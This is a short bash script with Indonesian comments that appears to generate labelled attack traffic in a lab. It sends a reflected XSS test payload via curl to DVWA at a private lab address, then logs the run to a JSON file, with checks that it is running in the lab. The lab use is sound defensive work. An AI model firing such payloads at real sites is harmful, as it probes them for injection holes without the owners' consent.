#!/bin/bash
# xss.sh — Skenario S3: XSS reflected/stored
# attack_type: web_xss
# expected_severity: medium
# Ulangi: 6×
# Alat: curl payload manual
# Jalankan: LAB_ACK=I_AM_IN_THE_LAB ./lab/scripts/xss.sh

set -euo pipefail

# Safety check - require LAB_ACK
if [ -z "$LAB_ACK" ] || [ "$LAB_ACK" != "I_AM_IN_THE_LAB" ]; then
    echo "DITOLAK: Set LAB_ACK=I_AM_IN_THE_LAB sebelum menjalankan skrip ini."
    exit 1
fi

# Source safety check
source "$(dirname "$0")/safety.sh"

# Target dan alat bisa di-override via env, tapi harus dalam subnet lab
TARGET="${TARGET:-172.28.0.20}"

# Record start time
START_TS=$(date -u +"%Y-%m-%dT%H:%M:%SZ")

# Jalankan payload XSS reflected ke DVWA
# Parameter: name, payload XSS sederhana
XSS_PAYLOAD="<script>alert('XSS')</script>"
curl_output=$(curl -s -G "http://$TARGET/dvwa/vulnerabilities/xss_r/" --data-urlencode "name=$XSS_PAYLOAD" 2>&1 || true)

# Record end time
END_TS=$(date -u +"%Y-%m-%dT%H:%M:%SZ")

# Duration estimate
DURATION_SECONDS=10

# Tulis ke attack_log.jsonl
RUN_ID="xss-$(date +%s)"
cat >> data/raw/attack_log.jsonl <<EOF
{"run_id":"$RUN_ID","attack_type":"web_xss","expected_severity":"medium","src_ip":"172.28.0.10","dst_ip":"$TARGET","start_ts":"$START_TS","end_ts":"$END_TS","tool":"curl","notes":"XSS reflected payload ke parameter name DVWA"}
EOF

echo "XSS test selesai. Run ID: $RUN_ID"